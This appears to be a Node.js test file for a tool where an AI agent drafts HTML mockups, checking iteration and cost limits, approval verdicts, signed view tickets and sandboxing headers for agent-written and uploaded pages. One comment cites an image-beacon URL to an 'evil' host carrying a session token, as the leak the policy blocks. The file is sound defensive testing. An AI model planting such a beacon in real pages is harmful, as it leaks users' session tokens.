/**
 * Camada 0 — the throwaway loop.
 *
 * The two properties that matter most are asserted here and are easy to lose in a later
 * refactor: iterating must move **no** stage fingerprint (or a running Execução halts),
 * and the render route must emit the sandbox headers (or an agent-written page can read
 * the session token out of localStorage).
 */
const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

const sessions = require('../lib/mockup-sessions');
const workSnapshot = require('../lib/work-snapshot');
const { RENDER_HEADERS, signTicket, ticketValid, TICKET_TTL_MS } = require('../lib/mockup-routes');
const { extractHtml, instructionsFor } = require('../lib/mockup-runner');

function project(over = {}) {
  return { id: 'prj_1', name: 'Reservas', mockupSessions: [], diagramArtifacts: [], ...over };
}

const SCREEN = '<!doctype html><html><body><h1>Reservas</h1></body></html>';

function seeded(turns = 1, html = SCREEN) {
  const p = project();
  const session = sessions.startSession(p, { promptText: 'Um ecrã para marcar mesas.' });
  let previous = '';
  for (let i = 0; i < turns; i += 1) {
    const body = typeof html === 'function' ? html(i) : html;
    sessions.addIteration(p, session.id, { html: body, costUsd: 0.01 }, previous);
    previous = body;
  }
  return { p, session: sessions.findSession(p, session.id) };
}

describe('the loop', () => {
  it('refuses to start without an intention to work from', () => {
    assert.throws(() => sessions.startSession(project(), { promptText: '  ' }), /duas ou três frases/);
  });

  it('records each turn and what it cost', () => {
    const { session } = seeded(3);
    assert.equal(session.iterations.length, 3);
    assert.equal(Number(session.spentUsd.toFixed(2)), 0.03);
  });

  it('stops at the iteration ceiling, and says what to do instead', () => {
    const p = project();
    const session = sessions.startSession(p, { promptText: 'Um ecrã.', maxIterations: 2 });
    sessions.addIteration(p, session.id, { html: SCREEN }, '');
    sessions.addIteration(p, session.id, { html: SCREEN }, SCREEN);
    const reason = sessions.blockedReason(sessions.findSession(p, session.id));
    assert.match(reason, /o problema está no pedido/);
    assert.throws(() => sessions.addIteration(p, session.id, { html: SCREEN }, SCREEN));
  });

  it('stops at the cost ceiling', () => {
    const p = project();
    const session = sessions.startSession(p, { promptText: 'Um ecrã.', maxCostUsd: 0.5 });
    sessions.addIteration(p, session.id, { html: SCREEN, costUsd: 0.6 }, '');
    assert.match(sessions.blockedReason(sessions.findSession(p, session.id)), /já gastou/);
  });

  it('rejects an empty screen rather than storing one', () => {
    const p = project();
    const session = sessions.startSession(p, { promptText: 'Um ecrã.' });
    assert.throws(() => sessions.addIteration(p, session.id, { html: '   ' }, ''), /vazio/);
  });
});

describe('the settling signal', () => {
  it('says the screen has stopped moving when barely anything changed', () => {
    const { p, session } = seeded(1);
    sessions.addIteration(p, session.id, { html: SCREEN.replace('Reservas</h1>', 'Reservas </h1>') }, SCREEN);
    const view = sessions.sessionView(sessions.findSession(p, session.id));
    assert.equal(view.settled, true);
    assert.match(view.settledHint, /estabilizou/);
  });

  it('stays quiet while the screen is still changing substantially', () => {
    const { p, session } = seeded(1);
    const rewritten = `<!doctype html><html><body>${
      Array.from({ length: 40 }, (_, i) => `<section><h2>Bloco ${i}</h2><p>Texto ${i}</p></section>`).join('\n')
    }</body></html>`;
    sessions.addIteration(p, session.id, { html: rewritten }, SCREEN);
    assert.equal(sessions.sessionView(sessions.findSession(p, session.id)).settled, false);
  });

  it('never claims settled on the first turn, which has nothing to compare against', () => {
    const { p, session } = seeded(1);
    assert.equal(sessions.sessionView(sessions.findSession(p, session.id)).settled, false);
    assert.equal(session.iterations[0].changedLines, 0);
  });
});

describe('iterating must not disturb anything the chain reads', () => {
  it('moves no stage fingerprint, however many turns it takes', () => {
    const p = project({
      intake: { answers: [{ questionId: 'quem-usa', answer: 'recepção' }] },
      discovery: 'algo',
      requirements: [{ id: 'FR-001', title: 'X' }],
    });
    const before = workSnapshot.stagesSnapshot(p, ['idea', 'discovery', 'requirements']);

    const session = sessions.startSession(p, { promptText: 'Um ecrã para marcar mesas.' });
    let previous = '';
    for (let i = 0; i < 5; i += 1) {
      const html = `${SCREEN}<!-- turn ${i} -->`;
      sessions.addIteration(p, session.id, { html, costUsd: 0.01 }, previous);
      previous = html;
    }

    assert.deepEqual(workSnapshot.stagesSnapshot(p, ['idea', 'discovery', 'requirements']), before);
  });

  it('moves the discovery fingerprint exactly once, on approval', () => {
    const { p, session } = seeded(2);
    const beforeApproval = workSnapshot.fingerprint(workSnapshot.stageSnapshot(p, 'discovery'));

    sessions.recordVerdict(p, session.id, session.iterations[0].id, 'changes');
    assert.equal(
      workSnapshot.fingerprint(workSnapshot.stageSnapshot(p, 'discovery')),
      beforeApproval,
      'asking for changes is still iterating, and must not move it',
    );

    // Approval is what the routes promote into diagramArtifacts.
    p.diagramArtifacts.push({
      id: 'diag_1', kind: 'mockup', title: 'Aprovado',
      mockupSessionId: session.id, mockupIterationId: session.iterations[1].id,
    });
    assert.notEqual(
      workSnapshot.fingerprint(workSnapshot.stageSnapshot(p, 'discovery')),
      beforeApproval,
    );
  });

  it('ignores a diagram that merely mentions a mockup in its title', () => {
    const p = project({
      diagramArtifacts: [{ id: 'd1', kind: 'diagram', title: 'Notas sobre o mockup e os ecrãs' }],
    });
    // The old regex matched on words in a title, so an unrelated text file could move
    // the discovery fingerprint and mark three personas stale.
    assert.deepEqual(workSnapshot.stageSnapshot(p, 'discovery').stage.mockups, []);
  });
});

describe('the three verdicts', () => {
  it('approving closes the session and names the version that won', () => {
    const { p, session } = seeded(2);
    const target = session.iterations[1].id;
    const after = sessions.recordVerdict(p, session.id, target, 'approved');
    assert.equal(after.status, 'approved');
    assert.equal(after.approvedIterationId, target);
    assert.match(sessions.blockedReason(after), /já foi aprovada/);
  });

  it('discarding closes it without promoting anything', () => {
    const { p, session } = seeded(1);
    const after = sessions.recordVerdict(p, session.id, session.iterations[0].id, 'discarded');
    assert.equal(after.status, 'discarded');
    assert.equal(after.approvedIterationId, '');
  });

  it('asking for changes keeps it open', () => {
    const { p, session } = seeded(1);
    const after = sessions.recordVerdict(p, session.id, session.iterations[0].id, 'changes');
    assert.equal(after.status, 'iterating');
    assert.equal(sessions.blockedReason(after), '');
  });

  it('refuses a verdict it does not offer', () => {
    const { p, session } = seeded(1);
    assert.throws(() => sessions.recordVerdict(p, session.id, session.iterations[0].id, 'talvez'), /desconhecida/);
  });
});

describe('serving agent-written HTML', () => {
  const csp = RENDER_HEADERS['Content-Security-Policy'];

  it('puts the document in an opaque origin, so it cannot reach localStorage', () => {
    // The bare `sandbox` directive with no allow-* tokens. It applies even when the URL
    // is opened top-level, which the iframe attribute alone does not.
    assert.match(csp, /(^|;\s*)sandbox(;|$)/);
    assert.doesNotMatch(csp, /allow-scripts/);
    assert.doesNotMatch(csp, /allow-same-origin/);
  });

  it('blocks script execution and every outbound request', () => {
    assert.match(csp, /default-src 'none'/);
    assert.doesNotMatch(csp, /script-src/);
    // img-src is data: only — no `<img src="https://evil/?token=">` beacon.
    assert.match(csp, /img-src data:/);
    assert.doesNotMatch(csp, /img-src[^;]*https/);
  });

  it('refuses to be framed elsewhere, submitted, or sniffed', () => {
    assert.match(csp, /frame-ancestors 'self'/);
    assert.match(csp, /form-action 'none'/);
    assert.match(csp, /base-uri 'none'/);
    assert.equal(RENDER_HEADERS['X-Content-Type-Options'], 'nosniff');
    assert.equal(RENDER_HEADERS['Cache-Control'], 'no-store');
  });
});

describe('the view ticket', () => {
  const os = require('node:os');
  const fs = require('node:fs');
  const path = require('node:path');
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mockup-ticket-'));
  const args = ['prj_1', 'mock_1', 'iter_1'];

  it('opens the one mockup it was issued for', () => {
    const ticket = signTicket(dataDir, ...args);
    assert.equal(ticketValid(dataDir, ...args, ticket), true);
  });

  it('does not open any other mockup, project or iteration', () => {
    const ticket = signTicket(dataDir, ...args);
    assert.equal(ticketValid(dataDir, 'prj_2', 'mock_1', 'iter_1', ticket), false);
    assert.equal(ticketValid(dataDir, 'prj_1', 'mock_2', 'iter_1', ticket), false);
    assert.equal(ticketValid(dataDir, 'prj_1', 'mock_1', 'iter_2', ticket), false);
  });

  it('expires, and an expired one is not merely old but refused', () => {
    const issued = Date.now() - (TICKET_TTL_MS * 2);
    const ticket = signTicket(dataDir, ...args, issued);
    assert.equal(ticketValid(dataDir, ...args, ticket), false);
  });

  it('cannot be forged by moving the expiry forward', () => {
    const ticket = signTicket(dataDir, ...args);
    const [, signature] = ticket.split('.');
    const stretched = `${Date.now() + 86400000}.${signature}`;
    assert.equal(ticketValid(dataDir, ...args, stretched), false);
  });

  it('refuses anything that is not a ticket', () => {
    for (const bad of ['', null, undefined, 'nonsense', '123', '.', 'abc.def']) {
      assert.equal(ticketValid(dataDir, ...args, bad), false, String(bad));
    }
  });
});

describe('reading a screen out of a model response', () => {
  it('takes the document out of a fenced block', () => {
    assert.match(extractHtml('Aqui está:\n```html\n<!doctype html><p>oi</p>\n```'), /^<!doctype html>/);
  });

  it('drops a preamble before the document', () => {
    assert.match(extractHtml('Claro! <!doctype html><html></html>'), /^<!doctype html>/);
  });

  it('wraps bare markup rather than throwing away a usable screen', () => {
    assert.match(extractHtml('<section><h1>Reservas</h1></section>'), /^<!doctype html>/);
  });

  it('returns nothing when there is no screen in the answer', () => {
    assert.equal(extractHtml('Não consigo fazer isso.'), '');
    assert.equal(extractHtml(''), '');
  });

  it('tells the agent the same rules the sandbox enforces', () => {
    const prompt = instructionsFor({
      session: { promptText: 'Um ecrã para marcar mesas.' },
      requestText: '',
      previousHtml: '',
    });
    assert.match(prompt, /Sem <script>/);
    assert.match(prompt, /Sem pedidos de rede/);
  });

  it('asks for an edit rather than a rewrite once a version exists', () => {
    const prompt = instructionsFor({
      session: { promptText: 'Um ecrã.' },
      requestText: 'Põe o botão em cima.',
      previousHtml: SCREEN,
    });
    assert.match(prompt, /não recomece do zero/);
    assert.match(prompt, /Põe o botão em cima/);
  });
});

describe('um ecrã trazido já feito', () => {
  const fs = require('fs');
  const os = require('os');
  const path = require('path');
  const express = require('../../server/node_modules/express');
  const multer = require('../../server/node_modules/multer');
  const { registerMockupRoutes, lerTrazido, RENDER_TRAZIDO } = require('../lib/mockup-routes');
  const PAGINA = '<!doctype html><html><head><title>Loja &amp; ecrãs</title></head><body><button>Ir</button><script>document.title = "x"</script></body></html>';

  async function servidor(t) {
    const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'trazido-'));
    const store = { projects: [project()] };
    const app = express();
    app.use(express.json());
    let ia = 0;
    registerMockupRoutes(app, {
      upload: multer({ storage: multer.memoryStorage(), limits: { fileSize: 64 * 1024 } }),
      authMiddleware: (req, res, next) => { req.auth = { user: { id: 'u1' } }; next(); },
      loadProjectForUser: (req, res, next) => { [req.loadedProject] = store.projects; next(); },
      requireProjectEditor: (req, res, next) => next(),
      updateStore: async (fn) => fn(store),
      appendActivity: () => {},
      nowIso: () => new Date().toISOString(),
      dataDir,
      readJson: async (p) => JSON.parse(fs.readFileSync(p, 'utf8')),
      writeJson: async (p, d) => fs.writeFileSync(p, JSON.stringify(d)),
      startMockupRun: async () => { ia += 1; return { html: SCREEN, costUsd: 0.01 }; },
    });
    const s = await new Promise((ok) => { const x = app.listen(0, () => ok(x)); });
    t.after(() => { s.close(); fs.rmSync(dataDir, { recursive: true, force: true }); });
    const base = `http://127.0.0.1:${s.address().port}/api/projects/prj_1/mockups`;
    const trazer = async (html, mais = {}, nome = 'ecrãs.html') => { const f = new FormData(); for (const [k, v] of Object.entries(mais)) f.append(k, v); if (html !== null) f.append('ficheiro', new Blob([html], { type: 'text/html' }), nome); const r = await fetch(`${base}/trazer`, { method: 'POST', body: f }); return { estado: r.status, ...(await r.json()) }; };
    const mandar = async (c, corpo = {}) => { const r = await fetch(`${base}/${c}`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(corpo) }); return { estado: r.status, ...(await r.json()) }; };
    const ver = async (id, it) => { const { ticket } = await mandar(`${id}/${it}/ticket`); return fetch(`${base}/${id}/${it}/render?t=${encodeURIComponent(ticket)}`); };
    return { trazer, mandar, ver, ias: () => ia };
  }

  it('entra como está, e mostra-se a funcionar', async (t) => {
    const { trazer, ver, ias } = await servidor(t);
    const { session } = await trazer(PAGINA);
    assert.deepEqual([session.title, session.iterations[0].origem, session.iterations[0].ficheiro, session.spentUsd], ['Loja & ecrãs', 'trazido', 'ecrãs.html', 0]);
    const r = await ver(session.id, session.latestIterationId);
    assert.equal(await r.text(), PAGINA);
    assert.equal(r.headers.get('content-security-policy'), RENDER_TRAZIDO['Content-Security-Policy']);
    assert.equal(ias(), 0);
  });

  it('não tem nada da plataforma, e não fala com mais ninguém', () => {
    const csp = RENDER_TRAZIDO['Content-Security-Policy'];
    assert.match(csp, /^sandbox allow-scripts/);
    assert.ok(!/allow-same-origin|allow-popups|allow-top-navigation|https?:|\*/.test(csp), csp);
    for (const x of ["default-src 'none'", "connect-src 'none'", "form-action 'none'", "frame-ancestors 'self'"]) assert.ok(csp.includes(x), x);
  });

  it('o que a IA desenha continua sem guiões', async (t) => {
    const { mandar, ver } = await servidor(t);
    const { session } = await mandar('', { promptText: 'Um ecrã para marcar mesas.' });
    const r = await mandar(`${session.id}/iterate`, { origem: 'trazido' });
    const p = await ver(session.id, r.session.latestIterationId);
    assert.equal(p.headers.get('content-security-policy'), RENDER_HEADERS['Content-Security-Policy']);
  });

  it('a IA não o redesenha, e a versão seguinte pede outro sim', async (t) => {
    const { trazer, mandar, ias } = await servidor(t);
    const { session } = await trazer(PAGINA, { title: 'Entrada' });
    const nao = await mandar(`${session.id}/iterate`, { requestText: 'maior' });
    assert.deepEqual([nao.estado, ias()], [409, 0]);
    await mandar(`${session.id}/verdict`, { iterationId: session.latestIterationId, verdict: 'approved' });
    const dois = (await trazer(PAGINA, { ecra: session.id })).session;
    assert.deepEqual([dois.id, dois.title, dois.iterations.length, dois.status, dois.settled], [session.id, 'Entrada', 2, 'iterating', false]);
  });

  it('diz porque não entra, e o que não vai abrir', async (t) => {
    const { trazer } = await servidor(t);
    assert.match((await trazer(null)).message, /Escolha o ficheiro/);
    assert.match((await trazer('%PDF-1.4', {}, 'a.html')).message, /não é uma página HTML/);
    assert.match((await trazer(`<html>${'x'.repeat(70000)}</html>`)).message, /grande demais/);
    assert.match((await trazer(PAGINA, { ecra: 'mock_nada' })).message, /já não existe/);
    const ler = (h) => lerTrazido({ buffer: Buffer.from(h) }).fora;
    assert.equal(ler('<html><script src="https://x.pt/a.js"></script></html>'), true);
    assert.equal(ler('<html><link rel="stylesheet" href="a.css"></html>'), true);
    assert.equal(ler('<html><img src="data:image/png;base64,AA"><script>const a = \'<img src="b.png">\'</script></html>'), false);
  });
});
